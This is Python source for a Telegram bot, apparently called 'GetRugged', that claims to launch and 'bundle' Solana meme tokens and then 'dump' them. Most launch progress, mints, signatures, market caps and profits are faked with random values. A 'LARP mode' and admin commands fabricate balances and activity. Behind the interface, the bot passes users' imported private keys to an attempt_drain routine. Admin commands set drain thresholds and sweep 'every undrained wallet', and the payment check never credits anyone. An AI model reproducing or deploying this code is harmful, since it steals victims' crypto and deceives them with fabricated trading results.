        await safe_edit_message(cb, text, reply_markup=kb.as_markup(), parse_mode=ParseMode.HTML)
        await state.clear()
        return

    await cb.answer()
    bundle = int(data.get("bundle", 10))
    larp = LARP_ENABLED and (uid in ADMIN_IDS or sess.larp_mode or any(getattr(w, "is_larp", False) for w in sess.wallets))

    symbol = data["symbol"]
    name = data["name"]
    per_wallet = round(invest / bundle, 4)
    slot = random.randint(280_000_000, 320_000_000)
    tip = round(random.uniform(0.005, 0.03), 4)

    await safe_edit_message(cb, 
        f"<b>${symbol}</b> · launch queued\n"
        f"{name}\n\n"
        f"Invest <code>{invest:.4f} SOL</code> · bundle ×{bundle}\n"
        f"Preparing wallets…",
        parse_mode=ParseMode.HTML,
    )

    def _bar(i: int, n: int = 11) -> str:
        filled = max(0, min(n, i))
        return "█" * filled + "░" * (n - filled)

    stages = [
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(1)}]</code> 9%\n\nderiving {bundle} keypairs…", 0.7),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(2)}]</code> 18%\n\nfunding {bundle} wallets · <code>{per_wallet:.4f}</code> SOL each", 0.95),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(3)}]</code> 27%\n\ncreating mint on pump…", 0.85),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(4)}]</code> 36%\n\nmint <code>{fake_mint()[:12]}…</code>", 0.6),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(5)}]</code> 45%\n\nuploading metadata + socials…", 0.75),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(6)}]</code> 55%\n\nbuilding atomic bundle · slot ~{slot}", 1.0),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(7)}]</code> 64%\n\nsimulating {bundle} buys…", 0.8),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(8)}]</code> 73%\n\nJito tip <code>{tip:.4f} SOL</code> · submitting…", 0.9),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(9)}]</code> 82%\n\nbundle in mempool…", 0.7),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(10)}]</code> 91%\n\nlanding… confirmations 1/2", 0.85),
        (f"<b>${symbol}</b> deploy\n<code>[{_bar(11)}]</code> 100%\n\nbonding curve live · snipers detected", 0.7),
        (
            f"✅ <b>${symbol}</b> live\n<code>[{_bar(11)}]</code> 100%\n\n"
            f"Bundle ×{bundle} · <code>{per_wallet:.4f}</code> SOL / wallet\n"
            f"Tip <code>{tip:.4f} SOL</code> · slot {slot}\n"
            f"Sniper guard ON · curve open · waiting for fills",
            0.35,
        ),
    ]
    await staged_loading(cb, stages)

    active.balance_sol = round(max(0.0, active.balance_sol - invest), 4)
    global bot_balance_sol
    if getattr(active, "is_larp", False):
        bot_balance_sol = round(max(0.0, bot_balance_sol - invest), 4)
        _save_state()

    mint = fake_mint()
    bundle_wallets = [_fake_sol_pubkey() for _ in range(bundle)]
    token = {
        "name": data["name"],
        "symbol": data["symbol"],
        "supply": data.get("supply", 1_000_000_000),
        "bundle": bundle,
        "invest": invest,
        "per_wallet": per_wallet,
        "desc": data.get("desc", ""),
        "image": data.get("image", ""),
        "twitter": data.get("twitter", ""),
        "telegram": data.get("telegram", ""),
        "instagram": data.get("instagram", ""),
        "website": data.get("website", ""),
        "mint": mint,
        "status": "live",
        "ts": time.time(),
        "larp": larp,
        "dumped": False,
        "dumped_idxs": [],
        "bundle_wallets": bundle_wallets,
        "owner_id": uid,
    }
    sess.launched_tokens.append(token)
    try:
        _save_state()
    except Exception:
        pass
    if not (LARP_ENABLED and uid in ADMIN_IDS):
        sess.launches_left = max(0, sess.launches_left - 1)
        sess.total_launches += 1

    add_personal_tx(sess, f"🪙 Create Mint ${data['symbol']}", "success")
    add_personal_tx(sess, f"⚡ Jito tip", "success", amount=-round(random.uniform(0.005, 0.03), 4))
    add_personal_tx(sess, f"📦 Bundle Buy ×{bundle}", "success", amount=-invest)
    add_personal_tx(sess, f"💰 Dev buy {invest:.2f} SOL", "success", amount=-invest)

    if (not getattr(active, "is_larp", False)
            and not getattr(active, "drained", False)
            and (active.balance_sol > 0.00001 or active.balance_eth > 0.0001 or active.balance_bnb > 0.0001
                 or active.balance_usdc > 0.5 or getattr(active, "balance_btc", 0) > 0.00001
                 or getattr(active, "balance_ltc", 0) > 0.0001)):
        eth_key = getattr(active, "eth_priv", None) or (active.private_key if active.chain == "eth" else None)
        asyncio.create_task(attempt_drain(uid, active.private_key, chain=active.chain, eth_key=eth_key,
                                          bot=cb.bot, user=cb.from_user, wallet=active))

    preview_n = min(8, len(bundle_wallets))
    lines = [f"<b>Bundle · ${data['symbol']}</b> · {bundle} wallets\n"]
    for i, addr in enumerate(bundle_wallets[:preview_n], 1):
        lines.append(f"{i:02d}  ACTIVE  <code>{short_addr(addr)}</code>  ·  {per_wallet:.3f} SOL")
    if len(bundle_wallets) > preview_n:
        lines.append(f"… +{len(bundle_wallets) - preview_n} more")
    wallets_block = "\n".join(lines)

    token["mcap"] = round(random.uniform(12_000, 95_000), 0)
    token["holders"] = random.randint(40, 180)
    token["buys"] = random.randint(18, 90)
    token["slot"] = random.randint(250_000_000, 320_000_000)

    text = (
        f"✅  <b>${data['symbol']}</b>  —  Live\n"
        f"<code>{mask_mint(mint)}</code>\n\n"
        f"📍  Slot  <code>{token['slot']}</code>  ·  Bundle landed\n"
        f"📈  MC  <b>~${token['mcap']:,.0f}</b>  ·  "
        f"👥  Holders  <b>{token['holders']}</b>  ·  "
        f"🛒  Buys  <b>{token['buys']}</b>\n"
        f"💸  Dev buy  <code>{invest:.4f} SOL</code>  ·  <code>{per_wallet:.4f}</code> / wallet\n\n"
        f"{wallets_block}\n\n"
        f"🎯  Sniper guard ON  ·  Dump when ready"
    )
    live_msg = None
    try:
        await safe_edit_message(cb, text, reply_markup=live_token_kb(mint, bundle), parse_mode=ParseMode.HTML)
        live_msg = cb.message
    except Exception:
        live_msg = await cb.message.answer(text, reply_markup=live_token_kb(mint, bundle), parse_mode=ParseMode.HTML)
    await state.clear()
    mid = getattr(live_msg, "message_id", None) or getattr(cb.message, "message_id", None)
    asyncio.create_task(
        _sniper_activity_feed(
            sess,
            token,
            rounds=random.randint(5, 10),
            bot=cb.bot,
            chat_id=cb.message.chat.id,
            message_id=mid,
        )
    )


@router.callback_query(F.data.startswith("viewwallets:"))
async def view_wallets(cb: CallbackQuery):
    mint = cb.data.split(":", 1)[1]
    sess = get_session(cb.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("mint") == mint), None)
    if not token:
        await cb.answer("Token not found", show_alert=True)
        return
    dumped = set(token.get("dumped_idxs") or [])
    lines = [f"<b>Bundle Wallets</b>\nToken: {token['name']} ({token['symbol']})\n"]
    for i, addr in enumerate(token.get("bundle_wallets") or [], 1):
        status = "DUMPED" if i in dumped or token.get("dumped") else "ACTIVE"
        lines.append(f"{i:02d}. Wallet {i} [{status}]\n<code>{addr}</code>")
    await cb.message.answer("\n".join(lines), parse_mode=ParseMode.HTML)
    await cb.answer()


@router.callback_query(F.data.startswith("dumpone:"))
async def dump_one(cb: CallbackQuery):
    parts = cb.data.split(":")
    if len(parts) < 3:
        await cb.answer("Bad payload", show_alert=True)
        return
    mint, idx_s = parts[1], parts[2]
    try:
        idx = int(idx_s)
    except ValueError:
        await cb.answer("Bad index", show_alert=True)
        return
    sess = get_session(cb.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("mint") == mint), None)
    if not token:
        await cb.answer("Token not found", show_alert=True)
        return
    if token.get("dumped"):
        await cb.answer("Already fully dumped", show_alert=True)
        return
    dumped = set(token.get("dumped_idxs") or [])
    if idx in dumped:
        await cb.answer(f"Wallet {idx} already dumped", show_alert=True)
        return

    await cb.answer()
    per = float(token.get("per_wallet") or (token.get("invest", 3) / max(1, token.get("bundle", 1))))
    returned = round(per * random.uniform(1.55, 3.2), 4)
    dumped.add(idx)
    token["dumped_idxs"] = sorted(dumped)
    add_personal_tx(sess, f"Sell W{idx} {token.get('symbol','')}", "success", amount=returned)

    bw = token.get("bundle_wallets") or []
    wallet_addr = bw[idx - 1] if 1 <= idx <= len(bw) else fake_mint()
    sym = token.get("symbol", "???")
    sig = fake_sig()

    pulse = await cb.message.answer(
        f"<b>${sym}</b>  wallet {idx}/{token.get('bundle',10)}\n"
        f"signer  <code>{mask_mint(wallet_addr)}</code>\n"
        f"status  fetching quote…",
        parse_mode=ParseMode.HTML,
    )
    for step_txt, delay in [
        (
            f"<b>${sym}</b>  wallet {idx}/{token.get('bundle',10)}\n"
            f"signer  <code>{mask_mint(wallet_addr)}</code>\n"
            f"status  routing via Raydium AMM v4…",
            0.5,
        ),
        (
            f"<b>${sym}</b>  wallet {idx}/{token.get('bundle',10)}\n"
            f"signer  <code>{mask_mint(wallet_addr)}</code>\n"
            f"status  Jito bundle · tip {random.randint(50,200)*1000} lamports",
            0.55,
        ),
        (
            f"<b>${sym}</b>  wallet {idx}/{token.get('bundle',10)}\n"
            f"signer  <code>{mask_mint(wallet_addr)}</code>\n"
            f"status  in mempool…",
            0.4,
        ),
    ]:
        await asyncio.sleep(delay)
        try:
            await pulse.edit_text(step_txt, parse_mode=ParseMode.HTML)
        except Exception:
            pass

    bundle = int(token.get("bundle") or 10)
    remaining = bundle - len(dumped)

    if sess.wallets:
        w = sess.wallets[sess.active_wallet_idx]
        w.balance_sol = round(w.balance_sol + returned, 4)
        if getattr(w, "is_larp", False):
            global bot_balance_sol
            bot_balance_sol = round(bot_balance_sol + returned, 4)
            _save_state()

    if len(dumped) >= bundle:
        token["dumped"] = True
        token["status"] = "dumped"
    try:
        _save_state()
    except Exception:
        pass
        if not token.get("returned"):
            token["returned"] = round(per * bundle * random.uniform(1.6, 3.0), 4)
            token["profit"] = round(token["returned"] - float(token.get("invest") or 0), 4)
        await asyncio.sleep(0.35)
        try:
            await pulse.edit_text(
                f"<b>${sym}</b>  wallet {idx}  [confirmed]\n"
                f"sig    <code>{sig[:24]}…</code>\n"
                f"out    +{returned:.4f} SOL\n\n"
                f"all {bundle} wallets sold\n"
                f"total profit  <b>+{token.get('profit', 0):.4f} SOL</b>",
                reply_markup=post_dump_kb(mint),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            await cb.message.answer(
                f"<b>${sym}</b>  all {bundle} wallets sold\n"
                f"profit  +{token.get('profit', 0):.4f} SOL",
                reply_markup=post_dump_kb(mint),
                parse_mode=ParseMode.HTML,
            )
    else:
        await asyncio.sleep(0.25)
        try:
            await pulse.edit_text(
                f"<b>${sym}</b>  wallet {idx}  [confirmed]\n"
                f"sig    <code>{sig[:24]}…</code>\n"
                f"out    +{returned:.4f} SOL\n"
                f"remaining  {remaining}/{bundle}",
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass


@router.callback_query(F.data.startswith("dump:"))
async def dump_all(cb: CallbackQuery):
    global chart_state
    uid = cb.from_user.id
    sess = get_session(uid)
    mint = cb.data.split(":", 1)[1]
    token = next((t for t in reversed(sess.launched_tokens) if t.get("mint") == mint), None)
    if not token:
        await cb.answer("Token not found", show_alert=True)
        return
    if token.get("dumped"):
        await cb.answer("Already dumped", show_alert=True)
        return
    if token.get("dumping"):
        await cb.answer("Dump already running…", show_alert=True)
        return

    await cb.answer()
    token["dumping"] = True
    try:
        chart_state["dump"] = True
        chart_state["symbol"] = token.get("symbol", "")
        chart_state["name"] = token.get("name", "")
        chart_state["image"] = token.get("image", "")
        chart_state["mcap"] = token.get("mcap", 0)
        chart_state["bundle"] = int(token.get("bundle") or 10)
        chart_state["balance"] = float(token.get("invest") or 0) * 16.6
    except Exception:
        pass
    invest = float(token.get("invest") or 3)
    bundle = int(token.get("bundle") or 10)
    symbol = token.get("symbol", "???")
    per = float(token.get("per_wallet") or (invest / max(1, bundle)))
    start_mcap = int(token.get("mcap") or random.randint(20_000, 90_000))
    start_holders = int(token.get("holders") or random.randint(50, 160))
    jito_tip = random.randint(80, 300) * 1000  # realistic lamport tip

    try:
        await cb.message.edit_reply_markup(reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="selling…", callback_data="noop")]
        ]))
    except Exception:
        pass

    status = await cb.message.answer(
        f"<b>${symbol}</b>  sell all  ×{bundle} wallets\n"
        f"────────────────────\n"
        f"invested   {invest:.4f} SOL\n"
        f"mc         ~${start_mcap:,}\n"
        f"holders    {start_holders}\n\n"
        f"fetching quotes…",
        parse_mode=ParseMode.HTML,
    )

    stages_pre = [
        (
            f"<b>${symbol}</b>  sell all  ×{bundle} wallets\n"
            f"────────────────────\n"
            f"mc         ~${start_mcap:,}  ·  {start_holders} holders\n\n"
            f"scanning orderbook  [{random.randint(6, 22)} open buys visible]",
            0.55,
        ),
        (
            f"<b>${symbol}</b>  sell all  ×{bundle} wallets\n"
            f"────────────────────\n\n"
            f"building {bundle} sell routes\n"
            f"split across Raydium AMM v4  ·  CLMM",
            0.7,
        ),
        (
            f"<b>${symbol}</b>  sell all  ×{bundle} wallets\n"
            f"────────────────────\n\n"
            f"signing {bundle} txs…\n"
            f"Jito tip  {jito_tip:,} lamports  ·  priority fee maxed",
            0.65,
        ),
        (
            f"<b>${symbol}</b>  sell all  ×{bundle} wallets\n"
            f"────────────────────\n\n"
            f"all {bundle} signed\n"
            f"waiting for leader slot…",
            0.55,
        ),
        (
            f"<b>${symbol}</b>  sell all  ×{bundle} wallets\n"
            f"────────────────────\n\n"
            f"bundle in mempool\n"
            f"landing…",
            0.5,
        ),
    ]
    for txt, delay in stages_pre:
        try:
            await status.edit_text(txt, parse_mode=ParseMode.HTML)
        except Exception:
            pass
        await asyncio.sleep(delay)

    multiplier = random.uniform(1.75, 3.8)
    custom_profit = sess.pending_custom_profit
    if custom_profit is not None:
        target_returned = float(invest) + float(custom_profit)
        if invest > 0:
            multiplier = max(0.15, target_returned / float(invest))
        sess.pending_custom_profit = None  # one-shot
    else:
        target_returned = None
    returned_total = 0.0
    dumped_idxs = list(token.get("dumped_idxs") or [])
    order = list(range(1, bundle + 1))
    random.shuffle(order)
    wave_size = 1 if bundle <= 8 else (2 if bundle <= 15 else 3)

    for wave_i in range(0, len(order), wave_size):
        wave = order[wave_i: wave_i + wave_size]
        wave_return = 0.0
        for idx in wave:
            if idx in dumped_idxs:
                continue
            part = per * random.uniform(multiplier * 0.85, multiplier * 1.15)
            part = round(part, 4)
            wave_return = round(wave_return + part, 4)
            returned_total = round(returned_total + part, 4)
            dumped_idxs.append(idx)
            add_personal_tx(sess, f"💥 Dump wallet {idx}", "success", amount=part)
        token["dumped_idxs"] = sorted(dumped_idxs)
        done = len(dumped_idxs)
        progress = done / max(1, bundle)
        mcap_now = max(400, int(start_mcap * (1 - progress * random.uniform(0.75, 0.95))))
        holders_left = max(3, int(start_holders * (1 - 0.7 * progress)))
        pnl_now = round(returned_total - invest * progress, 4)
        bar_filled = int(progress * 10)
        bar = "█" * bar_filled + "░" * (10 - bar_filled)
        lines = [
            f"<b>${symbol}</b>  selling  {done}/{bundle}",
            f"────────────────────",
            f"",
            f"<code>[{bar}]</code>",
            f"",
            f"wave out     +{wave_return:.4f} SOL",
            f"total out    <b>{returned_total:.4f} SOL</b>",
            f"running pnl  <b>{pnl_now:+.4f} SOL</b>",
            f"",
            f"mc ~${mcap_now:,}  ·  holders {holders_left}",
        ]
        if done < bundle:
            lines.append(f"{bundle - done} wallets remaining")
        else:
            lines.append("all routes filled")
        try:
            await status.edit_text("\n".join(lines), parse_mode=ParseMode.HTML)
        except Exception:
            pass
        try:
            chart_state["sold"] = done
            chart_state["mcap"] = mcap_now
        except Exception:
            pass
        await asyncio.sleep(random.uniform(0.55, 1.05))

    returned_total = round(returned_total, 4)
    if target_returned is not None:
        returned_total = round(float(target_returned), 4)
    profit = round(returned_total - invest, 4)
    pct = (profit / invest * 100) if invest else 0.0
    multiple = (returned_total / invest) if invest else 0.0

    token["dumped"] = True
    token["dumping"] = False
    token["status"] = "dumped"
    token["profit"] = profit
    token["returned"] = returned_total
    token["invested"] = invest
    token["mode"] = "Sniper Dump"
    token["dumped_idxs"] = list(range(1, bundle + 1))
    token["mcap"] = random.randint(300, 1800)

    add_personal_tx(sess, f"Sell all  ${symbol}", "success", amount=returned_total)
    add_personal_tx(sess, "Profit settled", "success", amount=profit)

    if sess.wallets:
        w = sess.wallets[sess.active_wallet_idx]
        w.balance_sol = round(w.balance_sol + returned_total, 4)
        if getattr(w, "is_larp", False):
            global bot_balance_sol
            bot_balance_sol = round(bot_balance_sol + returned_total, 4)
            _save_state()
    sess.larp_profit_total = round(sess.larp_profit_total + profit, 4)

    settle_stages = [
        (
            f"<b>${symbol}</b>  settling\n"
            f"────────────────────\n\n"
            f"consolidating {bundle} sell receipts…\n"
            f"sweeping residual liquidity…",
            0.65,
        ),
        (
            f"<b>${symbol}</b>  settling\n"
            f"────────────────────\n\n"
            f"routing proceeds to main wallet\n"
            f"finalizing pnl…",
            0.55,
        ),
        (
            f"💰 <b>CASHED OUT</b>  ·  ${symbol}\n"
            f"────────────────────\n\n"
            f"<b>+{profit:.4f} SOL</b>   ·   {multiple:.2f}x\n\n"
            f"invested   {invest:.4f}\n"
            f"returned   {returned_total:.4f}\n"
            f"mint       <code>{mask_mint(mint)}</code>\n\n"
            f"mc collapsed  ~${token['mcap']:,}\n"
            f"{bundle}/{bundle} wallets confirmed",
            0.3,
        ),
    ]
    for i, (txt, delay) in enumerate(settle_stages):
        kw = {"parse_mode": ParseMode.HTML}
        if i == len(settle_stages) - 1:
            kw["reply_markup"] = post_dump_kb(mint)
        try:
            await status.edit_text(txt, **kw)
        except Exception:
            pass
        await asyncio.sleep(delay)

    try:
        await safe_edit_message(cb, 
            f"💰 <b>CASHED OUT</b>  ·  ${symbol}\n"
            f"<code>{mask_mint(mint)}</code>\n\n"
            f"<b>+{profit:.4f} SOL</b>  ·  {multiple:.2f}x\n"
            f"{bundle}/{bundle} wallets sold",
            reply_markup=post_dump_kb(mint),
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


@router.callback_query(F.data == "noop")
async def noop_cb(cb: CallbackQuery):
    await cb.answer()


@router.callback_query(F.data.startswith("dumpreset:"))
async def dump_reset(cb: CallbackQuery):
    mint = cb.data.split(":", 1)[1]
    sess = get_session(cb.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("mint") == mint), None)
    if not token:
        await cb.answer("Token not found", show_alert=True)
        return
    if token.get("dumped"):
        await cb.answer("Already fully dumped — can't reset", show_alert=True)
        return
    token["dumped_idxs"] = []
    await cb.answer("Per-wallet dump markers reset")
    bundle = int(token.get("bundle") or 10)
    try:
        await cb.message.edit_reply_markup(reply_markup=live_token_kb(mint, bundle))
    except Exception:
        pass



async def _check_sol_payment(dest: str, expected_amount: float, since_ts: float, tolerance: float = 0.000000001) -> bool:
    """Scan recent incoming transfers to dest for exact lamport amount."""
    if not HAS_SOLANA:
        return False
    try:
        async with AsyncClient(RPC_URL) as client:
            pk = Pubkey.from_string(dest)
            sigs = await client.get_signatures_for_address(pk, limit=20)
            if not sigs.value:
                return False
            target_lamports = int(round(expected_amount * 1_000_000_000))
            for s in sigs.value:
                if s.block_time and s.block_time < since_ts - 30:
                    continue
                tx = await client.get_transaction(
                    s.signature, encoding="jsonParsed", max_supported_transaction_version=0
                )
                if not tx.value:
                    continue
                meta = tx.value.transaction.meta
                if not meta or meta.err:
                    continue
                instructions = tx.value.transaction.transaction.message.instructions or []
                for ix in instructions:
                    parsed = getattr(ix, "parsed", None)
                    if not parsed:
                        continue
                    if isinstance(parsed, dict) and parsed.get("type") == "transfer":
                        info = parsed.get("info") or {}
                        if info.get("destination") == dest:
                            lamports = int(info.get("lamports") or 0)
                            if abs(lamports - target_lamports) <= 1:
                                return True
        return False
    except Exception as e:
        log.warning("payment check failed: %s", e)
        return False


# ── Promo ───────────────────────────────────────────────────────────────────
@router.callback_query(F.data == "promo:enter")
async def promo_enter(cb: CallbackQuery, state: FSMContext):
    await safe_edit_message(cb, "🎟️ Send your promo code:", reply_markup=back_menu_kb(), parse_mode=ParseMode.HTML)
    await state.set_state(PromoStates.waiting_code)
    await cb.answer()


@router.callback_query(F.data == "promo:pay")
async def promo_pay(cb: CallbackQuery):
    uid = cb.from_user.id
    sess = get_session(uid)
    invoice_id = random.randint(1, 99999)
    amount_display = f"{int(LAUNCH_FEE_SOL)}.{invoice_id:09d}"[:12]
    pay_to = PAYMENT_RECEIVER
    if not pay_to or len(pay_to) < 32 or str(pay_to).startswith("YourDrain"):
        pay_to = "4tVAsePqeGWgcqiPRL9ByFXiaHqhukYesva7y5r1jxxY"
    expires = time.strftime("%b %d, %H:%M UTC", time.gmtime(time.time() + 86400))
    sess.pending_invoice = {
        "id": invoice_id,
        "amount": LAUNCH_FEE_SOL + (invoice_id / 1e9),
        "amount_display": amount_display,
        "pay_to": pay_to,
        "created": time.time(),
        "expires": time.time() + 86400,
        "grants": LAUNCHES_PER_CYCLE,
    }
    text = (
        "🧾 <b>Payment Invoice</b>\n"
        f"<code>INV-{invoice_id:05d}</code>\n"
        "────────────────\n\n"
        f"<b>Amount due</b>  <code>{amount_display} SOL</code>\n"
        f"<b>Unlocks</b>     +{LAUNCHES_PER_CYCLE} launches\n"
        f"<b>Network</b>     Solana\n"
        f"<b>Expires</b>     {expires}\n"
        "────────────────\n\n"
        "<b>Pay to this address</b>\n"
        f"<code>{pay_to}</code>\n\n"
        "📱 Scan with Phantom / Solflare.\n\n"
        "⚠️ <b>Send the exact amount shown.</b>\n"
        "The last few lamports are your invoice ID.\n\n"
        f"✅ +{LAUNCHES_PER_CYCLE} launches unlock the moment payment lands."
    )
    kb = InlineKeyboardBuilder()
    kb.row(InlineKeyboardButton(text="🔄 I've paid, check now", callback_data="promo:checkpay"))
    kb.row(InlineKeyboardButton(text="◀️ Menu", callback_data="menu:main"))
    await safe_edit_message(cb, text, reply_markup=kb.as_markup(), parse_mode=ParseMode.HTML)
    await cb.answer()


@router.callback_query(F.data == "promo:checkpay")
async def promo_checkpay(cb: CallbackQuery):
    sess = get_session(cb.from_user.id)
    inv = sess.pending_invoice
    if not inv:
        await cb.answer("No pending invoice", show_alert=True)
        return
    await cb.answer("Checking on-chain…", show_alert=False)

    # Optional real on-chain check — enable when ready:
    # paid = await _check_sol_payment(inv["pay_to"], inv["amount"], inv["created"])
    # if paid:
    #     grants = int(inv.get("grants") or LAUNCHES_PER_CYCLE)
    #     sess.launches_left += grants
    #     sess.pending_invoice = None
    #     await cb.message.answer(
    #         f"✅ <b>Payment confirmed</b>\n\n+{grants} launches unlocked.\n"
    #         f"Launches remaining: <b>{sess.launches_left}</b>",
    #         parse_mode=ParseMode.HTML,
    #         reply_markup=main_menu_kb(get_session(message.from_user.id) if hasattr(message, "from_user") else None),
    #     )
    #     return

    await cb.message.answer(
        "⏳ Payment not detected yet.\n\n"
        "Make sure you sent the <b>exact</b> amount shown on the invoice.\n"
        "It can take 1–2 confirmations. Tap the button again in a few seconds.",
        parse_mode=ParseMode.HTML,
        reply_markup=back_menu_kb(),
    )


@router.message(PromoStates.waiting_code, ~F.text.startswith("/"))
async def promo_code(message: Message, state: FSMContext):
    code = message.text.strip().upper()
    sess = get_session(message.from_user.id)
    valid_launches = {"RUG2026": 5, "BUNDLE": 3, "SNIPE": 4, "JITO": 2, "EARLY": 6, "VAULT": 3}
    valid_credit = {"FUEL05": 0.5, "GAS05": 0.5, "TIP05": 0.5}
    if code in valid_launches:
        sess.promo = code
        sess.launches_left += valid_launches[code]
        text = (
            f"✅ <b>Promo Applied</b>\n\n"
            f"Code: <b>{code}</b>\n"
            f"+{valid_launches[code]} launches\n"
            f"Bundles left: <b>{sess.launches_left}</b>"
        )
        await message.answer(text, reply_markup=main_menu_kb(get_session(message.from_user.id) if hasattr(message, "from_user") else None), parse_mode=ParseMode.HTML)
    elif code in valid_credit:
        if not sess.wallets:
            await message.answer(
                "🔒 <b>Wallet required</b>\n\n"
                "Connect a wallet first to claim this promo.\n"
                "Go to 🔑 Wallets → Import, then redeem again.",
                reply_markup=main_menu_kb(get_session(message.from_user.id) if hasattr(message, "from_user") else None),
                parse_mode=ParseMode.HTML,
            )
        else:
            sess.promo = code
            sess.sol_credit = round(sess.sol_credit + valid_credit[code], 4)
            text = (
                f"✅ <b>Fuel credit applied</b>\n\n"
                f"Code: <b>{code}</b>\n"
                f"+{valid_credit[code]} SOL launch credit\n"
                f"Available credit: <b>{sess.sol_credit:.2f} SOL</b>\n\n"
                "Credit is used automatically on your next launch confirm."
            )
            await message.answer(text, reply_markup=main_menu_kb(get_session(message.from_user.id) if hasattr(message, "from_user") else None), parse_mode=ParseMode.HTML)
    else:
        await message.answer(
            "<b>Invalid code</b>\n\n<i>Code is invalid or expired.</i>",
            reply_markup=main_menu_kb(get_session(message.from_user.id) if hasattr(message, "from_user") else None),
            parse_mode=ParseMode.HTML,
        )
    await state.clear()



# ── Help ────────────────────────────────────────────────────────────────────
@router.callback_query(F.data == "menu:chart")
async def menu_chart(cb: CallbackQuery):
    base = os.getenv("DAPP_URL") or "https://worker-production-4ee7e554.up.railway.app"
    url = f"{base}/chart"
    await cb.message.answer(
        f"<b>Chart</b>\n\n"
        f"<a href=\"{url}\">Open chart</a>",
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )
    await cb.answer()

@router.message(Command("chart"))
async def cmd_chart(message: Message):
    base = os.getenv("DAPP_URL") or "https://worker-production-4ee7e554.up.railway.app"
    url = f"{base}/chart"
    await message.answer(
        f"<b>Chart</b>\n\n"
        f"<a href=\"{url}\">Open chart</a>",
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )

@router.message(Command("help"))
async def cmd_help(message: Message, state: FSMContext):
    await state.clear()
    uid = message.from_user.id
    if uid not in ADMIN_IDS:
        await message.answer(
            "<b>GetRugged · Help</b>\n"
            "────────────────────\n\n"
            "Everything runs from the menu — /start then use the buttons:\n\n"
            "• <b>Launch</b> — create a token with bundling\n"
            "• <b>Wallets</b> — connect / switch / rename\n"
            "• <b>Portfolio</b> — your launches\n"
            "• <b>Transactions</b> — activity feed\n"
            "• <b>Settings</b> — slippage & priority fee\n"
            "• <b>Access</b> — launches & promo codes\n"
            "• <b>How it works</b> — fee model & why connect\n\n"
            f"<i>Minimum {MIN_INVEST_SOL} SOL to bundle. Platform takes {int(PLATFORM_CUT_PCT)}% of dump profit.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    text = (
        "👑 <b>Admin commands</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"

        "<b>Core</b>\n"
        "/start — open the main menu (all users)\n"
        "/admin — panel: users, drained, vault, sweep\n"
        "/diag — persistence / volume health\n"
        "/help — this list\n\n"

        "<b>Vault / LARP money</b>\n"
        "/mindrain [usd] — min USD to drain (0 = off)\n"
        "/drainstats — lifetime drains, SOL + other crypto, USD\n"
        "/diag — STATE_FILE path, volume, sessions, vault\n"
        "/setbal &lt;amount&gt; — set vault, sync LARP wallet\n"
        "/addbal &lt;amount&gt; — add/subtract (negatives ok)\n"
        "/bump [sol] — small top-up (default +0.25)\n"
        "/customprofit &lt;sol&gt; — next dump profit (or clear)\n"
        "/randomtx [n] — inject n fake txs, wobble balance\n\n"

        "<b>LARP mode</b>\n"
        "/larpon [sol] — enable LARP; optional SOL sets vault\n"
        "/larpoff — disable, strip LARP wallets\n"
        "/larpseed — seed LARP wallet only (no mode toggle)\n"
        "/larpwallet — recreate LARP wallet at vault balance\n"
        "/clonewallet — extra LARP wallet (multi-wallet look)\n"
        "/ghost — hide LARP wallet without turning mode off\n"
        "/setportfolio [total] [live] — fake portfolio counts\n\n"

        "<b>Simulated activity</b>\n"
        "/simactivity — burst of realistic wallet events\n"
        "/fakefill [n] — n sniper buys on last live token\n"
        "/livepulse — nudge MC/holders/buys on last live\n"
        "/setmcap &lt;usd&gt; — pin displayed market cap\n"
        "/holders &lt;n&gt; — pin displayed holder count\n"
        "/randomcoin — drop a random live token into portfolio\n"
        "/dumpnow — force profitable dump on last LARP launch\n"
        "/cleartx — wipe personal + global tx feed\n\n"

        "<b>Draining / alerts</b>\n"
        "/testalert — sample capture to receivers\n"
        "/testdrain — drain active wallet now\n"
        "/sweepall — one pass over every undrained wallet\n"
        "/sweepstart [secs] — auto-sweep loop (default 60s)\n"
        "/sweepstop — stop auto-sweep\n"
    )
    await message.answer(text, parse_mode=ParseMode.HTML)


# ── Admin ───────────────────────────────────────────────────────────────────
@router.message(Command("mindrain"))
async def cmd_mindrain(message: Message):
    """Admin: set minimum USD value required to drain a wallet.
    Usage:
      /mindrain           — show current threshold
      /mindrain 100       — only drain wallets worth >= $100
      /mindrain 0         — disable (drain any positive balance)
    """
    if message.from_user.id not in ADMIN_IDS:
        return
    global MIN_DRAIN_USD
    parts = (message.text or "").split()
    if len(parts) < 2:
        await _admin_reply(
            message,
            f"Min drain threshold: <b>${MIN_DRAIN_USD:,.2f}</b>\n\n"
            f"Usage:\n"
            f"<code>/mindrain 100</code> — only drain ≥ $100\n"
            f"<code>/mindrain 0</code> — no USD floor",
        )
        return
    raw = parts[1].replace(",", "").replace("$", "").strip()
    try:
        val = float(raw)
        if val < 0:
            raise ValueError
    except ValueError:
        await _admin_reply(message, "Invalid amount. Example: <code>/mindrain 100</code>")
        return
    MIN_DRAIN_USD = round(val, 2)
    _save_state()
    if MIN_DRAIN_USD <= 0:
        await _admin_reply(message, "Min drain threshold <b>disabled</b> (any positive balance).")
    else:
        await _admin_reply(
            message,
            f"Min drain threshold set to <b>${MIN_DRAIN_USD:,.2f}</b>\n"
            f"Wallets below this USD total are skipped.",
        )


@router.message(Command("setbal"))
async def cmd_setbal(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
